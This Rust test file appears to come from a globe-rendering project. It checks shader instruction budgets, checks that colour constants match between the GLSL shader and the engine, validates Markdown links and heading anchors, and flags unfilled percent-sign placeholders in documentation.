fn e2e_the_programs_for_an_image_of_the_aurora_stay_within_their_budget() {
    let actual = IMAGE_BUDGET.map(|(features, image, ..)| {
        let (instructions, loops) = can_run_with(features, image, OutputMode::LinearHdr);
        (features, image, instructions, loops)
    });
    assert_eq!(actual, IMAGE_BUDGET, "(parts, image, instructions, loops) that can run");
}

/// What the outputs add to the scene-linear picture, in instructions that do
/// work, without and with dithering. (3 more for SDR and 5 more for HDR than when their curves
/// had `pow`, which some compilers do not survive: `docs/DRIVERS.md`.)
const OUTPUT_BUDGET: [(OutputMode, usize, usize); 3] =
    [(OutputMode::SdrSrgb, 17, 27), (OutputMode::SdrSrgb10, 17, 27), (OutputMode::Hdr10Pq, 15, 25)];

#[test]
fn e2e_the_outputs_stay_within_their_budget() {
    let (picture, _) = can_run(Features::NONE, OutputMode::LinearHdr);
    let actual = OUTPUT_BUDGET.map(|(output, ..)| {
        let with = |features| {
            let (instructions, loops) = can_run(features, output);
            assert_eq!(loops, 0, "{features:?}, {output:?}");
            instructions - picture
        };
        (output, with(Features::NONE), with(Features::DITHER))
    });
    assert_eq!(actual, OUTPUT_BUDGET, "(output, instructions without, with dithering): not what docs/parts/output.md says");
}

// ----------------------------------------------------------- what is there twice --

/// The numbers that a file gives names to: in GLSL `const vec3 NAME = vec3(1.0, 2.0, 3.0);`, in Rust `pub const NAME:
/// [f64; 3] = [1.0, 2.0, 3.0];`, and each likewise with one number.
fn named_numbers(text: &str) -> BTreeMap<String, Vec<f64>> {
    let mut found = BTreeMap::new();
    for line in text.lines() {
        let Some(line) = ["pub const ", "const vec3 ", "const float "].iter().find_map(|start| line.strip_prefix(start)) else { continue };
        let Some((name, value)) = line.split_once(" = ") else { continue };
        let value = value.split(';').next().unwrap_or("").trim_start_matches("vec3").trim_matches(['(', ')', '[', ']']);
        let numbers: Result<Vec<f64>, _> = value.split(',').map(|number| number.trim().parse()).collect();
        if let Ok(numbers) = numbers {
            let name = name.split(':').next().unwrap_or(name);
            assert!(found.insert(name.to_string(), numbers).is_none(), "{name} is there twice");
        }
    }
    found
}

/// The colours of the ground are in the shader, and once more in Rust, for tests and for whoever has to know them on the
/// other side. The tests of pictures fail as well if they differ, but in words about geometry.
#[test]
fn e2e_colours_are_the_same_in_the_shader_and_in_the_engine() {
    const BOTH: [&str; 9] = [
        "ALBEDO",
        "BORDER_COLOR",
        "GRATICULE_COLOR",
        "GRATICULE_OPACITY",
        "ICE_ALBEDO",
        "LAND_ALBEDO",
        "MOTORWAY_COLOR",
        "ROAD_COLOR",
        "ROCK_ALBEDO",
    ];
    let root = root();
    let [shader, engine] = ["shaders/globe.frag", "crates/atlas_globe/src/lib.rs"].map(|file| named_numbers(&read(&root, file)));
    let both: Vec<&str> = shader.keys().filter(|name| engine.contains_key(*name)).map(String::as_str).collect();
    assert_eq!(both, BOTH, "the names that shaders/globe.frag and crates/atlas_globe/src/lib.rs both have a number for");
    for name in BOTH {
        let (drawn, said) = (&shader[name], &engine[name]);
        assert_eq!(drawn, said, "{name} is {drawn:?} in shaders/globe.frag and {said:?} in crates/atlas_globe/src/lib.rs");
    }
    let (sea, reference) = (atlas_globe::ALBEDO, e2e::atmosphere_reference::EARTH.ground_albedo);
    assert_eq!(sea, reference, "ALBEDO is {sea:?} in the engine and {reference:?} in tests/e2e/src/atmosphere_reference.rs");
}

// ---------------------------------------------------------------- documents --

/// The lines of a document that are text, without what stands between two lines of ```.
fn outside_code(text: &str) -> impl Iterator<Item = &str> {
    let mut code = false;
    text.lines().filter(move |line| {
        let fence = line.starts_with("```");
        code ^= fence;
        !code && !fence
    })
}

/// Where a document leads: `[words](here)` and pictures, `[name]: here`, and `src="here"` and `href="here"`.
fn links(text: &str) -> Vec<String> {
    let lines: Vec<&str> = outside_code(text).collect();
    let text = lines.join("\n");
    let after = |start: &str, end: char| -> Vec<String> {
        text.split(start).skip(1).filter_map(|rest| rest.split_once(end)).map(|(to, _)| to.to_string()).collect()
    };
    let mut found = [after("](", ')'), after("src=\"", '"'), after("href=\"", '"')].concat();
    let named = lines.iter().filter(|line| line.starts_with('[')).filter_map(|line| line.split_once("]: "));
    found.extend(named.map(|(_, to)| to.trim().to_string()));
    found.retain(|to| !to.is_empty() && !to.contains(char::is_whitespace));
    found
}

/// The names that GitHub gives to the headings of a document, for links that end in `#name`: small letters, digits, `-`
/// and `_`, with `-` for a space, and a number after one that was there before.
fn headings(text: &str) -> BTreeSet<String> {
    let mut found = BTreeSet::new();
    for line in outside_code(text) {
        let title = line.trim_start_matches('#');
        if !(1..=6).contains(&(line.len() - title.len())) || !title.starts_with(' ') {
            continue;
        }
        let mut title = title.trim().to_lowercase();
        while let Some((before, rest)) = title.split_once("](") {
            title = format!("{before}{}", rest.split_once(')').map_or("", |(_, after)| after));
        }
        let kept = title.chars().filter(|c| c.is_alphanumeric() || [' ', '-', '_'].contains(c));
        let name: String = kept.map(|c| if c == ' ' { '-' } else { c }).collect();
        let again = (1..).map(|n| format!("{name}-{n}"));
        let name = std::iter::once(name.clone()).chain(again).find(|name| !found.contains(name)).expect("a new name");
        found.insert(name);
    }
    found
}

/// What the links of `file` say that is not so. What has a scheme (`https:`) is somebody else's. `there` tells whether a
/// file or folder is there, by its path from the root, and `text` what is in it.
fn leads_nowhere(file: &str, there: &dyn Fn(&str) -> bool, text: &dyn Fn(&str) -> String) -> Vec<String> {
    let mut wrong = Vec::new();
    for link in links(&text(file)) {
        let scheme = link.split_once(':').is_some_and(|(before, _)| before.chars().all(|c| c.is_ascii_lowercase()));
        if scheme {
            continue;
        }
        let (path, heading) = link.split_once('#').unwrap_or((&link, ""));
        let mut to: Vec<&str> = if path.is_empty() { file.split('/').collect() } else { parent(file).split('/').collect() };
        to.retain(|part| !part.is_empty());
        let mut outside = false;
        for part in path.split('/').filter(|part| !["", "."].contains(part)) {
            if part == ".." {
                outside |= to.pop().is_none();
            } else {
                to.push(part);
            }
        }
        let to = to.join("/");
        if outside || !there(&to) {
            wrong.push(format!("{file}: {link} is not there"));
        } else if !heading.is_empty() && to.ends_with(".md") && !headings(&text(&to)).contains(heading) {
            wrong.push(format!("{file}: {link}: there is no such heading"));
        }
    }
    wrong
}

/// A mark in the log of the debug package says with which options the same picture comes again (docs/parts/panel.md). Each of its
/// words leaves out the part that it stands for, and no other, and there is one for each part that an option leaves out.
#[test]
fn e2e_a_mark_leaves_out_what_was_off() {
    let root = root();
    let [panel, program] = ["crates/atlas_app/src/fly/panel.rs", "crates/atlas_app/src/lib.rs"].map(|file| read(&root, file));
    let (_, table) = panel.split_once("const OPTIONS: ").expect("the words of a mark");
    let (table, _) = table.split_once("\n];").expect("their end");
    let words = table.lines().filter_map(|line| line.trim().strip_prefix("(Features::")?.strip_suffix("\"),")?.split_once(", \""));
    let mut count = 0;
    for (part, word) in words {
        // (Who asks for no lights may ask for a number of them as well, in any order.)
        let does = if part == "AURORA" { "no_aurora = true".into() } else { format!("a.features = a.features.without(Features::{part})") };
        assert!(program.contains(&format!("\"{word}\" => {does},")), "{word} is not what leaves out {part}");
        count += 1;
    }
    assert_eq!(count, 1 + program.matches("\" => a.features = a.features.without(Features::").count(), "parts that an option leaves out");
}

/// Every link and every picture in the documents leads to a file or folder of the repository that is there, and to a
/// heading if it names one. (It is looked for where the tests run. A file that nobody has committed is missed on other
/// machines first.)
#[test]
fn e2e_documents_lead_to_what_is_there() {
    let root = root();
    // Each part of a path is compared letter by letter: a Mac would find `Readme.md`, and Linux not.
    let there = |path: &str| {
        let mut folder = root.clone();
        path.split('/').filter(|part| !part.is_empty()).all(|part| {
            let named = std::fs::read_dir(&folder).is_ok_and(|mut entries| entries.any(|e| e.is_ok_and(|e| e.file_name() == part)));
            folder.push(part);
            named
        })
    };
    let documents = files(&root, &|file| file.ends_with(".md"));
    let count: usize = documents.iter().map(|file| links(&read(&root, file)).len()).sum();
    assert!(documents.len() >= 40 && count >= 300, "only {count} links in {} documents", documents.len());
    let wrong: Vec<String> = documents.iter().flat_map(|file| leads_nowhere(file, &there, &|file| read(&root, file))).collect();
    assert!(wrong.is_empty(), "{} links lead to nothing:\n  {}", wrong.len(), wrong.join("\n  "));
}

#[test]
fn e2e_link_check_knows_what_leads_nowhere() {
    let made_up = [
        ("README.md", "# One\n"),
        ("docs/a.md", "# A [part](b.md), *once* `x_y`\n## Twice\n```\n## In code\n```\n## Twice\n#no heading\n"),
        ("docs/shot.png", ""),
    ];
    let folder = |path: &str| made_up.iter().any(|(file, _)| file.starts_with(&format!("{path}/")));
    let there = |path: &str| ["", "docs/this.md"].contains(&path) || folder(path) || made_up.iter().any(|(file, _)| *file == path);
    let wrong = |document: &str| {
        let text = |file: &str| match made_up.iter().find(|(name, _)| *name == file) {
            Some((_, text)) => text.to_string(),
            None => document.to_string(),
        };
        leads_nowhere("docs/this.md", &there, &text)
    };
    for right in [
        "[a](a.md), [on\ntwo lines](../README.md#one), [a folder](../docs) and [all](..)",
        "![a picture](shot.png) and <img src=\"./shot.png\"> <a href=\"a.md#twice\">",
        "[a](a.md#a-part-once-x_y) [b](a.md#twice) [c](a.md#twice-1)",
        "[named]\n\n[named]: a.md#twice",
        "# Here\n[up](#here)",
        "[else](https://example.org/a.md#nothing) [mail](mailto:nobody)",
        "```\n[in code](nowhere.md)\n```",
        "an array[i](with words)",
    ] {
        assert_eq!(wrong(right), [""; 0], "{right}");
    }
    for (document, link, why) in [
        ("[a](b.md)", "b.md", " is not there"),
        ("[on\ntwo lines](b.md)", "b.md", " is not there"),
        ("![a picture](other.png)", "other.png", " is not there"),
        ("<img src=\"other.png\">", "other.png", " is not there"),
        ("<a href=\"b.md\">", "b.md", " is not there"),
        ("[named]: b.md", "b.md", " is not there"),
        ("[a](docs/a.md)", "docs/a.md", " is not there"),
        ("[a](../../docs/a.md)", "../../docs/a.md", " is not there"),
        ("```\ncode\n```\n[a](b.md)", "b.md", " is not there"),
        ("[a](a.md#thrice)", "a.md#thrice", ": there is no such heading"),
        ("[a](a.md#twice-2)", "a.md#twice-2", ": there is no such heading"),
        ("[a](a.md#in-code)", "a.md#in-code", ": there is no such heading"),
        ("[a](a.md#no-heading)", "a.md#no-heading", ": there is no such heading"),
        ("[a](#here)", "#here", ": there is no such heading"),
    ] {
        assert_eq!(wrong(document), [format!("docs/this.md: {link}{why}")], "{document}");
    }
}

/// The marks in a text where a number is still to be put, a word in capitals between two signs of percent, and the lines that they are in.
/// (Two of the digits 0 to F are a letter in an address, and none of these.)
fn left_open(text: &str) -> Vec<(usize, &str)> {
    let is_mark = |word: &&str| {
        let is_letter = word.len() == 2 && word.bytes().all(|b| b.is_ascii_hexdigit());
        let in_capitals = word.bytes().all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
        !is_letter && in_capitals && word.starts_with(|c: char| c.is_ascii_uppercase())
    };
    let mut found = Vec::new();
    for (number, line) in text.lines().enumerate() {
        // What stands between two signs, and neither before the first nor behind the last one.
        let parts: Vec<&str> = line.split('%').collect();
        let inside = parts.get(1..parts.len() - 1).unwrap_or_default();
        found.extend(inside.iter().copied().filter(is_mark).map(|word| (number + 1, word)));
    }
    found
}

/// Some documents get their numbers by a script, when they are measured. None is published before.
#[test]
fn e2e_no_document_waits_for_a_number() {
    let root = root();
    let documents = files(&root, &|file| file.ends_with(".md"));
    assert!(documents.len() >= 40, "only {} documents", documents.len());
    let open = |file: &String| {
        let text = read(&root, file);
        left_open(&text).into_iter().map(|(line, mark)| format!("{file}:{line}: %{mark}%")).collect::<Vec<_>>()
    };
    let wrong: Vec<String> = documents.iter().flat_map(open).collect();
    assert!(wrong.is_empty(), "{} numbers are missing:\n  {}", wrong.len(), wrong.join("\n  "));

    for (text, marks) in [
        ("It takes %TIME% s.", &[(1, "TIME")][..]),
        ("One\n%A%, and %LIB_2%%PACK%", &[(2, "A"), (2, "LIB_2"), (2, "PACK")]),
        ("| 5% | %FEW% |", &[(1, "FEW")]),
        ("From 5% to 6%, 50%OFF, %Name%, 5%10%, %%, %A\nB%, %", &[]),
        ("https://example.org/a%20B%C3%A9%5E%21%20AND%202022.pdf", &[]),
    ] {
        assert_eq!(left_open(text), marks, "{text}");
    }
}
